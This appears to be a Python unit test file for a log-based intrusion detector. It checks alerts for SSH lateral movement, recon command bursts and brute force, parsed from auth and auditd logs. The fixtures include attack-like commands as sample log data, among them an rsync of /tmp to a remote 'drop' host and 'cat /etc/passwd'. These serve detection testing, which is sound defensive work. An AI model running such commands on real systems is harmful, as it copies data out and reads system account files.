    def test_outbound_ssh_after_compromise_emits_lateral_movement_critical(self):
        self.reset_runtime_state()
        for line in (
            "2026-04-26T18:22:00.498504+01:00 host sshd[36819]: "
            "Accepted password for socuser from 192.168.56.102 port 49780 ssh2",
            "2026-04-26T18:22:20.498504+01:00 host sudo:  socuser : "
            "TTY=pts/1 ; PWD=/home/socuser ; USER=root ; COMMAND=/usr/bin/whoami",
        ):
            event = parse_line(line)
            add_event(event)
            process_event(event)

        lateral_event = parse_line(
            "2026-04-26T18:22:30.498504+01:00 host bash[4005]: "
            "socuser: COMMAND=ssh deploy@10.0.0.44"
        )
        add_event(lateral_event)
        alerts = process_event(lateral_event)

        lateral_alerts = [
            alert for alert in alerts
            if alert["type"] == "LATERAL_MOVEMENT_SSH"
        ]
        self.assertEqual(len(lateral_alerts), 1)
        self.assertEqual(lateral_alerts[0]["severity"], "CRITICAL")
        self.assertEqual(lateral_alerts[0]["ip"], "192.168.56.102")
        self.assertEqual(lateral_alerts[0]["user"], "socuser")
        self.assertEqual(lateral_alerts[0]["command"], "ssh deploy@10.0.0.44")

    def test_auditd_execve_parses_live_shell_command(self):
        self.reset_runtime_state()
        audit_ts = datetime(2026, 4, 26, 18, 22, 30).timestamp()

        self.assertIsNone(parse_line(
            f"type=SYSCALL msg=audit({audit_ts:.3f}:420): "
            "arch=c000003e syscall=59 success=yes tty=pts/4 uid=1001 acct=\"socuser\""
        ))
        event = parse_line(
            f"type=EXECVE msg=audit({audit_ts:.3f}:420): "
            "argc=2 a0=\"ssh\" a1=\"fake@192.168.56.102\""
        )

        self.assertEqual(event["event_type"], "shell_command")
        self.assertEqual(event["timestamp"].strftime("%Y-%m-%d %H:%M:%S"), "2026-04-26 18:22:30")
        self.assertEqual(event["user"], "socuser")
        self.assertEqual(event["ip"], "local")
        self.assertEqual(event["src_ip"], "local")
        self.assertIsNone(event["src_port"])
        self.assertEqual(event["command"], "ssh fake@192.168.56.102")

    def test_auditd_execve_before_syscall_still_parses_shell_command(self):
        self.reset_runtime_state()
        audit_ts = datetime(2026, 4, 26, 18, 22, 31).timestamp()

        self.assertIsNone(parse_line(
            f"type=EXECVE msg=audit({audit_ts:.3f}:421): "
            "argc=4 a0=\"rsync\" a1=\"-az\" a2=\"/tmp/\" "
            "a3=\"backup@192.168.56.103:/drop/\""
        ))
        event = parse_line(
            f"type=SYSCALL msg=audit({audit_ts:.3f}:421): "
            "arch=c000003e syscall=59 success=yes tty=pts/4 uid=1001 acct=\"socuser\""
        )

        self.assertEqual(event["event_type"], "shell_command")
        self.assertEqual(event["user"], "socuser")
        self.assertEqual(event["command"], "rsync -az /tmp/ backup@192.168.56.103:/drop/")

    def test_auditd_non_interactive_recon_does_not_return_shell_command(self):
        self.reset_runtime_state()

        for index, command in enumerate(("uname", "id")):
            audit_ts = datetime(2026, 4, 26, 18, 22, 32 + index).timestamp()
            record_id = 430 + index
            syscall = (
                f"type=SYSCALL msg=audit({audit_ts:.3f}:{record_id}): "
                "arch=c000003e syscall=59 success=yes tty=(none) uid=1001 acct=\"socuser\""
            )
            execve = (
                f"type=EXECVE msg=audit({audit_ts:.3f}:{record_id}): "
                f"argc=1 a0=\"{command}\""
            )

            self.assertIsNone(parse_line(syscall))
            self.assertIsNone(parse_line(execve))

    def test_live_auditd_ssh_after_compromise_emits_lateral_movement_critical(self):
        self.reset_runtime_state()
        for line in (
            "2026-04-26T18:22:00.498504+01:00 host sshd[36819]: "
            "Accepted password for socuser from 192.168.56.102 port 49780 ssh2",
            "2026-04-26T18:22:20.498504+01:00 host sudo:  socuser : "
            "TTY=pts/1 ; PWD=/home/socuser ; USER=root ; COMMAND=/usr/bin/whoami",
        ):
            event = parse_line(line)
            add_event(event)
            process_event(event)

        audit_ts = datetime(2026, 4, 26, 18, 22, 30).timestamp()
        audit_lines = (
            f"type=SYSCALL msg=audit({audit_ts:.3f}:422): "
            "arch=c000003e syscall=59 success=yes tty=pts/4 uid=1001 acct=\"socuser\"",
            f"type=EXECVE msg=audit({audit_ts:.3f}:422): "
            "argc=2 a0=\"ssh\" a1=\"fake@192.168.56.102\"",
        )

        alerts = []
        lateral_event = None
        for line in audit_lines:
            event = parse_line(line)
            if not event:
                continue
            lateral_event = event
            add_event(event)
            alerts.extend(process_event(event))

        lateral_alerts = [
            alert for alert in alerts
            if alert["type"] == "LATERAL_MOVEMENT_SSH"
        ]

        self.assertEqual(lateral_event["event_type"], "shell_command")
        self.assertEqual(lateral_event["ip"], "192.168.56.102")
        self.assertEqual(lateral_event["src_ip"], "192.168.56.102")
        self.assertEqual(lateral_event["src_port"], 49780)
        self.assertEqual(len(lateral_alerts), 1)
        self.assertEqual(lateral_alerts[0]["severity"], "CRITICAL")
        self.assertEqual(lateral_alerts[0]["ip"], "192.168.56.102")
        self.assertEqual(lateral_alerts[0]["user"], "socuser")
        self.assertEqual(lateral_alerts[0]["command"], "ssh fake@192.168.56.102")
        self.assertEqual(lateral_alerts[0]["remote_target"], "192.168.56.102")
        self.assertEqual(lateral_alerts[0]["tool"], "ssh")

    def test_lateral_movement_incident_summary_renders_in_dashboard_and_detail(self):
        alert = self.alert(
            "LATERAL_MOVEMENT_SSH",
            "HIGH",
            ip="192.168.56.102",
            user="socuser",
        )
        alert.update({
            "command": "ssh fake@192.168.56.102",
            "remote_target": "192.168.56.102",
            "tool": "ssh",
        })

        created = incident.update_incident(
            alert,
            timeline_from_alert(alert),
            success=False,
            compromise=False,
        )

        with dashboard_app.test_client() as client:
            dashboard_response = client.get("/")
            incidents_response = client.get("/incidents")
            detail_response = client.get(f"/incidents/{created['id']}")

        expected_summary = "socuser executed SSH to 192.168.56.102"
        expected_recommendation = (
            "Investigate source host, verify if SSH activity is authorized, isolate system if suspicious."
        )
        dashboard_html = dashboard_response.get_data(as_text=True)
        incidents_html = incidents_response.get_data(as_text=True)
        detail_html = detail_response.get_data(as_text=True)
        self.assertEqual(created["summary"], expected_summary)
        self.assertEqual(created["triage_recommendation"], "NEEDS_REVIEW")
        self.assertEqual(created["recommendation"], expected_recommendation)
        self.assertEqual(dashboard_response.status_code, 200)
        self.assertEqual(incidents_response.status_code, 200)
        self.assertEqual(detail_response.status_code, 200)
        self.assertIn(expected_summary, dashboard_html)
        self.assertIn(expected_summary, incidents_html)
        self.assertIn(expected_summary, detail_html)
        self.assertIn(expected_recommendation, incidents_html)
        self.assertIn(expected_recommendation, detail_html)

    def test_live_audit_pair_with_named_auid_emits_lateral_movement(self):
        self.reset_runtime_state()
        for line in (
            "2026-04-26T18:22:00.498504+01:00 host sshd[36819]: "
            "Accepted password for socuser from 192.168.56.102 port 49780 ssh2",
            "2026-04-26T18:22:20.498504+01:00 host sudo:  socuser : "
            "TTY=pts/1 ; PWD=/home/socuser ; USER=root ; COMMAND=/usr/bin/whoami",
        ):
            event = parse_line(line)
            add_event(event)
            process_event(event)

        audit_ts = datetime(2026, 4, 26, 18, 22, 30).timestamp()
        syscall = (
            f"type=SYSCALL msg=audit({audit_ts:.3f}:1965): "
            "arch=c000003e syscall=59 success=yes tty=pts/4 exit=0 a0=55b7 a1=55b8 "
            "auid=1001 uid=1001 gid=1001 euid=1001 suid=1001 fsuid=1001 "
            "comm=\"ssh\" exe=\"/usr/bin/ssh\" key=\"execve\" "
            "AUID=\"socuser\" UID=\"socuser\""
        )
        execve = (
            f"type=EXECVE msg=audit({audit_ts:.3f}:1965): "
            "argc=2 a0=\"ssh\" a1=\"fake@192.168.56.102\""
        )

        self.assertIsNone(parse_line(syscall))
        lateral_event = parse_line(execve)
        add_event(lateral_event)
        alerts = process_event(lateral_event)

        lateral_alerts = [
            alert for alert in alerts
            if alert["type"] == "LATERAL_MOVEMENT_SSH"
        ]

        self.assertEqual(lateral_event["event_type"], "shell_command")
        self.assertEqual(lateral_event["user"], "socuser")
        self.assertEqual(lateral_event["command"], "ssh fake@192.168.56.102")
        self.assertEqual(lateral_event["ip"], "192.168.56.102")
        self.assertEqual(lateral_event["src_ip"], "192.168.56.102")
        self.assertEqual(len(lateral_alerts), 1)
        self.assertEqual(lateral_alerts[0]["type"], "LATERAL_MOVEMENT_SSH")
        self.assertEqual(lateral_alerts[0]["severity"], "CRITICAL")

    def test_exact_live_audit_pair_syscall_then_execve_returns_shell_command(self):
        self.reset_runtime_state()
        syscall = (
            "type=SYSCALL msg=audit(1777592459.506:32755): arch=c000003e "
            "syscall=59 success=yes tty=pts/4 exit=0 a0=55b7 a1=55b8 "
            "auid=1001 uid=1001 gid=1001 euid=1001 suid=1001 fsuid=1001 "
            "comm=\"ssh\" exe=\"/usr/bin/ssh\" key=\"execve\" "
            "AUID=\"socuser\" UID=\"socuser\""
        )
        execve = (
            "type=EXECVE msg=audit(1777592459.506:32755): "
            "argc=2 a0=\"ssh\" a1=\"fake@192.168.56.102\""
        )
        cwd = "type=CWD msg=audit(1777592459.506:32755): cwd=\"/home/socuser\""

        self.assertIsNone(parse_line(syscall))
        event = parse_line(execve)

        self.assertIsNotNone(event)
        self.assertEqual(event["event_type"], "shell_command")
        self.assertEqual(event["user"], "socuser")
        self.assertEqual(event["command"], "ssh fake@192.168.56.102")
        self.assertEqual(event["ip"], "local")
        self.assertEqual(event["src_ip"], "local")
        self.assertEqual(event["audit_id"], "32755")
        self.assertIsNone(parse_line(cwd))
        self.assertIsNone(parse_line(execve))

    def test_multiple_execve_records_same_audit_id_emit_one_shell_command(self):
        self.reset_runtime_state()
        syscall = (
            "type=SYSCALL msg=audit(1777592460.506:32756): arch=c000003e "
            "syscall=59 success=yes tty=pts/4 uid=1001 acct=\"socuser\""
        )
        execve = (
            "type=EXECVE msg=audit(1777592460.506:32756): "
            "argc=2 a0=\"ssh\" a1=\"fake@192.168.56.102\""
        )
        duplicate_execve = (
            "type=EXECVE msg=audit(1777592460.506:32756): "
            "argc=2 a0=\"ssh\" a1=\"fake@192.168.56.102\""
        )

        self.assertIsNone(parse_line(syscall))
        events = [
            event for event in (
                parse_line(execve),
                parse_line(duplicate_execve),
                parse_line(duplicate_execve),
            )
            if event
        ]

        self.assertEqual(len(events), 1)
        self.assertEqual(events[0]["event_type"], "shell_command")
        self.assertEqual(events[0]["audit_id"], "32756")
        self.assertEqual(events[0]["command"], "ssh fake@192.168.56.102")

    def test_exact_live_audit_pair_after_compromise_emits_one_lateral_alert(self):
        self.reset_runtime_state()
        audit_time = datetime.fromtimestamp(1777592459.506)
        success_time = audit_time - timedelta(seconds=30)
        sudo_time = audit_time - timedelta(seconds=10)

        for line in (
            f"{success_time.strftime('%Y-%m-%dT%H:%M:%S')}.000000+01:00 host sshd[36819]: "
            "Accepted password for socuser from 192.168.56.102 port 49780 ssh2",
            f"{sudo_time.strftime('%Y-%m-%dT%H:%M:%S')}.000000+01:00 host sudo:  socuser : "
            "TTY=pts/1 ; PWD=/home/socuser ; USER=root ; COMMAND=/usr/bin/whoami",
        ):
            event = parse_line(line)
            add_event(event)
            process_event(event)

        syscall = (
            "type=SYSCALL msg=audit(1777592459.506:32755): arch=c000003e "
            "syscall=59 success=yes tty=pts/4 exit=0 a0=55b7 a1=55b8 "
            "auid=1001 uid=1001 gid=1001 euid=1001 suid=1001 fsuid=1001 "
            "comm=\"ssh\" exe=\"/usr/bin/ssh\" key=\"execve\" "
            "AUID=\"socuser\" UID=\"socuser\""
        )
        execve = (
            "type=EXECVE msg=audit(1777592459.506:32755): "
            "argc=2 a0=\"ssh\" a1=\"fake@192.168.56.102\""
        )
        cwd = "type=CWD msg=audit(1777592459.506:32755): cwd=\"/home/socuser\""

        alerts = []
        self.assertIsNone(parse_line(syscall))
        lateral_event = parse_line(execve)
        add_event(lateral_event)
        alerts.extend(process_event(lateral_event))
        self.assertIsNone(parse_line(cwd))
        duplicate_event = parse_line(execve)

        lateral_alerts = [
            alert for alert in alerts
            if alert["type"] == "LATERAL_MOVEMENT_SSH"
        ]

        self.assertIsNone(duplicate_event)
        self.assertEqual(lateral_event["event_type"], "shell_command")
        self.assertEqual(lateral_event["user"], "socuser")
        self.assertEqual(lateral_event["command"], "ssh fake@192.168.56.102")
        self.assertEqual(lateral_event["ip"], "192.168.56.102")
        self.assertEqual(lateral_event["src_ip"], "192.168.56.102")
        self.assertEqual(len(lateral_alerts), 1)
        self.assertEqual(lateral_alerts[0]["type"], "LATERAL_MOVEMENT_SSH")
        self.assertEqual(lateral_alerts[0]["severity"], "CRITICAL")
        self.assertEqual(lateral_alerts[0]["ip"], "192.168.56.102")
        self.assertEqual(lateral_alerts[0]["user"], "socuser")

    def test_phase_4b_live_success_sudo_and_exact_audit_pair_correlate(self):
        self.reset_runtime_state()
        audit_time = datetime.fromtimestamp(1777667928.133)
        success_time = audit_time - timedelta(seconds=30)
        sudo_time = audit_time - timedelta(seconds=10)
        log_lines = (
            f"{success_time.strftime('%Y-%m-%dT%H:%M:%S')}.000000+01:00 ubuntu sshd[36819]: "
            "Accepted password for socuser from 192.168.56.102 port 49780 ssh2",
            f"{sudo_time.strftime('%Y-%m-%dT%H:%M:%S')}.000000+01:00 ubuntu sudo:  socuser : "
            "TTY=pts/1 ; PWD=/home/socuser ; USER=root ; COMMAND=/usr/bin/whoami",
            "type=SYSCALL msg=audit(1777667928.133:50571): arch=c000003e "
            "syscall=59 success=yes tty=pts/4 exit=0 a0=55b7 a1=55b8 "
            "auid=1001 uid=1001 gid=1001 euid=1001 suid=1001 fsuid=1001 "
            "comm=\"ssh\" exe=\"/usr/bin/ssh\" key=\"execve\" "
            "AUID=\"socuser\" UID=\"socuser\"",
            "type=EXECVE msg=audit(1777667928.133:50571): "
            "argc=2 a0=\"ssh\" a1=\"fake@192.168.56.102\"",
        )
        emitted_alerts = []
        lateral_event = None

        for line in log_lines:
            event = parse_line(line)
            if not event:
                continue

            add_event(event)
            if event.get("audit_id") == "50571":
                lateral_event = event

            for alert in process_event(event):
                for incident_alert in [alert] + correlation.correlate_alert(alert):
                    timeline, success, compromise = get_timeline(
                        incident_alert["ip"],
                        incident_alert["user"],
                    )
                    if "related_alerts" in incident_alert:
                        timeline = incident_alert["timeline"]
                    elif not timeline:
                        timeline = timeline_from_alert(incident_alert)

                    emitted_alerts.append(incident_alert)
                    incident.update_incident(
                        incident_alert,
                        timeline,
                        success,
                        compromise,
                    )

        alerts_by_type = {alert["type"]: alert for alert in emitted_alerts}

        self.assertEqual(lateral_event["event_type"], "shell_command")
        self.assertEqual(lateral_event["user"], "socuser")
        self.assertEqual(lateral_event["ip"], "192.168.56.102")
        self.assertEqual(lateral_event["src_ip"], "192.168.56.102")
        self.assertEqual(lateral_event["command"], "ssh fake@192.168.56.102")
        self.assertIn("PRIVILEGE_ESCALATION", alerts_by_type)
        self.assertIn("HOST_COMPROMISE_CRITICAL", alerts_by_type)
        self.assertIn("LATERAL_MOVEMENT_SSH", alerts_by_type)
        self.assertEqual(alerts_by_type["HOST_COMPROMISE_CRITICAL"]["ip"], "192.168.56.102")
        self.assertEqual(alerts_by_type["HOST_COMPROMISE_CRITICAL"]["user"], "socuser")
        self.assertEqual(alerts_by_type["LATERAL_MOVEMENT_SSH"]["severity"], "CRITICAL")
        self.assertEqual(alerts_by_type["LATERAL_MOVEMENT_SSH"]["ip"], "192.168.56.102")
        self.assertEqual(alerts_by_type["LATERAL_MOVEMENT_SSH"]["user"], "socuser")

    def test_live_collector_drains_exact_69613_audit_burst_to_lateral_movement(self):
        self.reset_runtime_state()
        auth_log = Path(self.tempdir.name) / "auth.log"
        audit_log = Path(self.tempdir.name) / "audit.log"
        auth_log.write_text("")
        audit_log.write_text("")

        audit_time = datetime.fromtimestamp(1777674065.011)
        success_time = audit_time - timedelta(seconds=30)
        sudo_time = audit_time - timedelta(seconds=10)
        auth_lines = [
            f"{success_time.strftime('%Y-%m-%dT%H:%M:%S')}.000000+01:00 ubuntu sshd[36819]: "
            "Accepted password for socuser from 192.168.56.102 port 49780 ssh2\n",
            f"{sudo_time.strftime('%Y-%m-%dT%H:%M:%S')}.000000+01:00 ubuntu sudo:  socuser : "
            "TTY=pts/1 ; PWD=/home/socuser ; USER=root ; COMMAND=/usr/bin/whoami\n",
        ]
        audit_lines = [
            "type=SYSCALL msg=audit(1777674065.011:69613): arch=c000003e "
            "syscall=59 success=yes tty=pts/4 exit=0 a0=55b7 a1=55b8 "
            "auid=1001 uid=1001 gid=1001 euid=1001 suid=1001 fsuid=1001 "
            "comm=\"ssh\" exe=\"/usr/bin/ssh\" key=\"execve\" "
            "AUID=\"socuser\" UID=\"socuser\"\n",
            "type=EXECVE msg=audit(1777674065.011:69613): "
            "argc=2 a0=\"ssh\" a1=\"fake@192.168.56.102\"\n",
            "type=CWD msg=audit(1777674065.011:69613): cwd=\"/home/socuser\"\n",
            "type=PATH msg=audit(1777674065.011:69613): "
            "item=0 name=\"/usr/bin/ssh\" inode=123 dev=08:01 mode=0100755\n",
            "type=PROCTITLE msg=audit(1777674065.011:69613): "
            "proctitle=7373680066616B65403139322E3136382E35362E313032\n",
        ]
        expected_line_count = len(auth_lines) + len(audit_lines)
        opened = threading.Event()
        appended = threading.Event()
        collected_lines = []
        errors = []
        original_sleep = collector_module.time.sleep

        def wake_when_appended(_seconds):
            opened.set()
            appended.wait(1)

        def collect_lines():
            try:
                live_lines = follow_logs((str(auth_log), str(audit_log)), replay=False)
                for _ in range(expected_line_count):
                    collected_lines.append(next(live_lines))
                live_lines.close()
            except Exception as exc:
                errors.append(exc)

        try:
            collector_module.time.sleep = wake_when_appended
            thread = threading.Thread(target=collect_lines)
            thread.start()
            self.assertTrue(opened.wait(1))
            with auth_log.open("a") as auth_file:
                auth_file.writelines(auth_lines)
            with audit_log.open("a") as audit_file:
                audit_file.writelines(audit_lines)
            appended.set()
            thread.join(2)
        finally:
            collector_module.time.sleep = original_sleep

        self.assertEqual(errors, [])
        self.assertEqual(len(collected_lines), expected_line_count)

        emitted_alerts = []
        lateral_event = None
        for line in collected_lines:
            event = parse_line(line)
            if not event:
                continue

            add_event(event)
            if event.get("audit_id") == "69613":
                lateral_event = event

            for alert in process_event(event):
                emitted_alerts.extend([alert] + correlation.correlate_alert(alert))

        alerts_by_type = {alert["type"]: alert for alert in emitted_alerts}

        self.assertEqual(lateral_event["event_type"], "shell_command")
        self.assertEqual(lateral_event["user"], "socuser")
        self.assertEqual(lateral_event["command"], "ssh fake@192.168.56.102")
        self.assertEqual(lateral_event["ip"], "192.168.56.102")
        self.assertEqual(lateral_event["src_ip"], "192.168.56.102")
        self.assertIn("HOST_COMPROMISE_CRITICAL", alerts_by_type)
        self.assertIn("LATERAL_MOVEMENT_SSH", alerts_by_type)
        self.assertEqual(alerts_by_type["LATERAL_MOVEMENT_SSH"]["severity"], "CRITICAL")
        self.assertEqual(alerts_by_type["LATERAL_MOVEMENT_SSH"]["ip"], "192.168.56.102")
        self.assertEqual(alerts_by_type["LATERAL_MOVEMENT_SSH"]["user"], "socuser")

    def test_lateral_movement_rule_registered_once_and_emits_single_alert(self):
        self.reset_runtime_state()
        lateral_rules = [
            rule for rule in RULES
            if getattr(rule, "__name__", "").endswith(".lateral_movement")
        ]
        event = parse_line(
            "2026-04-26T18:26:00.498504+01:00 host bash[4006]: "
            "analyst: COMMAND=ssh backup@10.0.0.22"
        )
        alerts = process_event(event)
        lateral_alerts = [
            alert for alert in alerts
            if alert["type"] == "LATERAL_MOVEMENT_SSH"
        ]

        self.assertEqual(len(lateral_rules), 1)
        self.assertEqual(len(lateral_alerts), 1)

    def test_noisy_auditd_commands_do_not_return_shell_command(self):
        self.reset_runtime_state()
        commands = (
            ("sh", "-c", "true"),
            ("bash", "-c", "true"),
            ("dash", "-c", "true"),
            ("python3", "-c", "print('ok')"),
            ("grep", "needle", "/var/log/auth.log"),
            ("tail", "-f", "/var/log/auth.log"),
            ("wc", "-l", "/var/log/audit/audit.log"),
            ("clear",),
            ("true",),
            ("sleep", "1"),
            ("echo", "ok"),
            ("systemd-executor",),
            ("nm-dispatcher",),
            ("sadc",),
            ("sa1",),
            ("debian-sa1",),
        )

        for index, args in enumerate(commands):
            audit_ts = datetime(2026, 4, 26, 18, 30, index).timestamp()
            record_id = 8000 + index
            syscall = (
                f"type=SYSCALL msg=audit({audit_ts:.3f}:{record_id}): "
                "arch=c000003e syscall=59 success=yes tty=pts/4 uid=1001 acct=\"socuser\""
            )
            execve_args = " ".join(
                f"a{arg_index}=\"{arg}\""
                for arg_index, arg in enumerate(args)
            )
            execve = (
                f"type=EXECVE msg=audit({audit_ts:.3f}:{record_id}): "
                f"argc={len(args)} {execve_args}"
            )

            self.assertIsNone(parse_line(syscall))
            event = parse_line(execve)
            self.assertIsNone(event)

    def test_four_recon_auditd_commands_trigger_one_recon_burst(self):
        self.reset_runtime_state()
        alerts = []
        commands = (
            ("whoami",),
            ("id",),
            ("hostname",),
            ("uname", "-a"),
        )

        for index, args in enumerate(commands):
            audit_ts = datetime(2026, 4, 26, 18, 31, index).timestamp()
            record_id = 8100 + index
            syscall = (
                f"type=SYSCALL msg=audit({audit_ts:.3f}:{record_id}): "
                "arch=c000003e syscall=59 success=yes tty=pts/4 uid=1001 acct=\"socuser\""
            )
            execve_args = " ".join(
                f"a{arg_index}=\"{arg}\""
                for arg_index, arg in enumerate(args)
            )
            execve = (
                f"type=EXECVE msg=audit({audit_ts:.3f}:{record_id}): "
                f"argc={len(args)} {execve_args}"
            )

            self.assertIsNone(parse_line(syscall))
            event = parse_line(execve)
            self.assertEqual(event["event_type"], "shell_command")
            alerts.extend(process_event(event))

        recon_alerts = [
            alert for alert in alerts
            if alert["type"] == "RECON_COMMAND_BURST"
        ]
        self.assertEqual(len(recon_alerts), 1)
        self.assertEqual(recon_alerts[0]["commands"], ["whoami", "id", "hostname", "uname"])

    def test_motd_style_auditd_recon_does_not_trigger_recon_burst(self):
        self.reset_runtime_state()
        alerts = []
        commands = (
            ("uname", "-a"),
            ("id",),
            ("find", "/", "-name", "release"),
            ("env",),
        )

        for index, args in enumerate(commands):
            audit_ts = datetime(2026, 4, 26, 18, 31, 20 + index).timestamp()
            record_id = 8200 + index
            syscall = (
                f"type=SYSCALL msg=audit({audit_ts:.3f}:{record_id}): "
                "arch=c000003e syscall=59 success=yes tty=(none) uid=1001 acct=\"socuser\""
            )
            execve_args = " ".join(
                f"a{arg_index}=\"{arg}\""
                for arg_index, arg in enumerate(args)
            )
            execve = (
                f"type=EXECVE msg=audit({audit_ts:.3f}:{record_id}): "
                f"argc={len(args)} {execve_args}"
            )

            self.assertIsNone(parse_line(syscall))
            event = parse_line(execve)
            self.assertIsNone(event)
            if event:
                alerts.extend(process_event(event))

        self.assertNotIn(
            "RECON_COMMAND_BURST",
            [alert["type"] for alert in alerts],
        )

    def test_four_explicit_recon_commands_trigger_one_recon_burst(self):
        self.reset_runtime_state()
        alerts = []

        for offset, command in enumerate(("whoami", "id", "hostname", "uname -a")):
            event = parse_line(
                f"2026-04-26T18:31:{offset:02d}.498504+01:00 host bash[410{offset}]: "
                f"socuser: COMMAND={command}"
            )
            alerts.extend(process_event(event))

        recon_alerts = [
            alert for alert in alerts
            if alert["type"] == "RECON_COMMAND_BURST"
        ]
        self.assertEqual(len(recon_alerts), 1)
        self.assertEqual(recon_alerts[0]["severity"], "MEDIUM")
        self.assertEqual(recon_alerts[0]["attempts"], 4)
        self.assertEqual(
            recon_alerts[0]["commands"],
            ["whoami", "id", "hostname", "uname"],
        )

    def test_recon_burst_cooldown_suppresses_duplicate_alerts(self):
        self.reset_runtime_state()
        alerts = []
        commands = (
            "whoami",
            "id",
            "hostname",
            "uname -a",
            "ip addr",
            "ss -tulpn",
            "cat /etc/passwd",
        )

        for offset, command in enumerate(commands):
            event = parse_line(
                f"2026-04-26T18:32:{offset:02d}.498504+01:00 host bash[420{offset}]: "
                f"socuser: COMMAND={command}"
            )
            alerts.extend(process_event(event))

        recon_alerts = [
            alert for alert in alerts
            if alert["type"] == "RECON_COMMAND_BURST"
        ]
        self.assertEqual(len(recon_alerts), 1)

    def test_lateral_movement_still_triggers_after_recon_filtering(self):
        self.reset_runtime_state()
        for line in (
            "2026-04-26T18:33:00.498504+01:00 host sshd[36819]: "
            "Accepted password for socuser from 192.168.56.102 port 49780 ssh2",
            "2026-04-26T18:33:05.498504+01:00 host bash[4301]: "
            "socuser: COMMAND=pwd",
            "2026-04-26T18:33:10.498504+01:00 host sudo:  socuser : "
            "TTY=pts/1 ; PWD=/home/socuser ; USER=root ; COMMAND=/usr/bin/whoami",
        ):
            event = parse_line(line)
            add_event(event)
            process_event(event)

        event = parse_line(
            "2026-04-26T18:33:20.498504+01:00 host bash[4302]: "
            "socuser: COMMAND=ssh deploy@10.0.0.44"
        )
        add_event(event)
        alerts = process_event(event)
        lateral_alerts = [
            alert for alert in alerts
            if alert["type"] == "LATERAL_MOVEMENT_SSH"
        ]

        self.assertEqual(len(lateral_alerts), 1)
        self.assertEqual(lateral_alerts[0]["severity"], "CRITICAL")
        self.assertEqual(lateral_alerts[0]["ip"], "192.168.56.102")
        self.assertEqual(lateral_alerts[0]["user"], "socuser")

    def test_lateral_movement_timeline_has_one_audit_shell_command(self):
        self.reset_runtime_state()
        audit_ts = datetime(2026, 4, 26, 18, 34, 20).timestamp()
        log_lines = (
            "2026-04-26T18:34:00.498504+01:00 host sshd[36819]: "
            "Accepted password for socuser from 192.168.56.102 port 49780 ssh2",
            "2026-04-26T18:34:10.498504+01:00 host sudo:  socuser : "
            "TTY=pts/1 ; PWD=/home/socuser ; USER=root ; COMMAND=/usr/bin/whoami",
            f"type=SYSCALL msg=audit({audit_ts:.3f}:8100): arch=c000003e "
            "syscall=59 success=yes tty=pts/4 uid=1001 acct=\"socuser\"",
            f"type=EXECVE msg=audit({audit_ts:.3f}:8100): "
            "argc=2 a0=\"ssh\" a1=\"deploy@10.0.0.44\"",
        )
        updated = None

        for line in log_lines:
            event = parse_line(line)
            if not event:
                continue

            add_event(event)
            for alert in process_event(event):
                for incident_alert in [alert] + correlation.correlate_alert(alert):
                    timeline, success, compromise = get_timeline(
                        incident_alert["ip"],
                        incident_alert["user"],
                    )
                    if "related_alerts" in incident_alert:
                        timeline = incident_alert["timeline"]
                    elif not timeline:
                        timeline = timeline_from_alert(incident_alert)

                    updated = incident.update_incident(
                        incident_alert,
                        timeline,
                        success,
                        compromise,
                    )

        self.assertIsNotNone(updated)
        self.assertEqual(updated["alert_type"], "LATERAL_MOVEMENT_SSH")
        shell_entries = [
            entry for entry in updated["timeline"]
            if entry["event"] == "ssh deploy@10.0.0.44"
        ]
        self.assertEqual(len(shell_entries), 1)
        self.assertEqual(
            [entry["event"] for entry in updated["timeline"]],
            ["success_login", "sudo whoami", "ssh deploy@10.0.0.44"],
        )

    def test_refeeding_same_shell_command_does_not_duplicate_timeline(self):
        self.reset_runtime_state()
        event = parse_line(
            "2026-04-26T18:35:00.498504+01:00 host bash[4401]: "
            "socuser: COMMAND=ssh deploy@10.0.0.44"
        )

        add_event(event)
        add_event(event)
        timeline, success, compromise = get_timeline("local", "socuser")

        self.assertEqual(
            timeline,
            [{"time": "18:35:00", "event": "ssh deploy@10.0.0.44"}],
        )
        self.assertFalse(success)
        self.assertFalse(compromise)

    def test_same_shell_command_in_same_second_dedupes_semantically(self):
        self.reset_runtime_state()
        first = parse_line(
            "2026-04-26T18:36:00.100000+01:00 host bash[4402]: "
            "socuser: COMMAND=ssh deploy@10.0.0.44"
        )
        second = parse_line(
            "2026-04-26T18:36:00.900000+01:00 host bash[4403]: "
            "socuser: COMMAND=ssh deploy@10.0.0.44"
        )

        add_event(first)
        add_event(second)
        timeline, success, compromise = get_timeline("local", "socuser")

        self.assertEqual(
            timeline,
            [{"time": "18:36:00", "event": "ssh deploy@10.0.0.44"}],
        )
        self.assertFalse(success)
        self.assertFalse(compromise)

    def test_different_shell_commands_in_same_second_are_kept(self):
        self.reset_runtime_state()
        first = parse_line(
            "2026-04-26T18:37:00.100000+01:00 host bash[4404]: "
            "socuser: COMMAND=ssh deploy@10.0.0.44"
        )
        second = parse_line(
            "2026-04-26T18:37:00.900000+01:00 host bash[4405]: "
            "socuser: COMMAND=ssh backup@10.0.0.45"
        )

        add_event(first)
        add_event(second)
        timeline, success, compromise = get_timeline("local", "socuser")

        self.assertEqual(
            timeline,
            [
                {"time": "18:37:00", "event": "ssh deploy@10.0.0.44"},
                {"time": "18:37:00", "event": "ssh backup@10.0.0.45"},
            ],
        )
        self.assertFalse(success)
        self.assertFalse(compromise)

    def test_ubuntu_2404_iso_failed_logins_trigger_medium_ssh_brute_force(self):
        self.reset_runtime_state()
        alerts = []

        for index in range(5):
            event = parse_line(
                f"2026-04-26T18:21:{50 + index:02d}.498504+01:00 hostname sshd[36819]: "
                "Failed password for invalid user fakeuser from 192.168.56.102 "
                f"port {44212 + index} ssh2"
            )
            alerts.extend(process_event(event))

        brute_force_alerts = [
            alert for alert in alerts
            if alert["type"] == "SSH_BRUTE_FORCE"
        ]

        self.assertEqual(len(brute_force_alerts), 1)
        self.assertEqual(brute_force_alerts[0]["severity"], "MEDIUM")
        self.assertEqual(brute_force_alerts[0]["ip"], "192.168.56.102")
        self.assertEqual(brute_force_alerts[0]["user"], "fakeuser")
        self.assertEqual(brute_force_alerts[0]["attempts"], 5)

    def test_ssh_brute_force_ten_failures_is_high(self):
        self.reset_runtime_state()
        alerts = []

        for index in range(10):
            event = parse_line(
                f"2026-04-26T18:22:{index:02d}.498504+01:00 hostname sshd[36819]: "
                "Failed password for fakeuser from 192.168.56.102 "
                f"port {44300 + index} ssh2"
            )
            alerts.extend(process_event(event))

        brute_force_alerts = [
            alert for alert in alerts
            if alert["type"] == "SSH_BRUTE_FORCE"
        ]

        self.assertEqual([alert["severity"] for alert in brute_force_alerts], ["MEDIUM", "HIGH"])
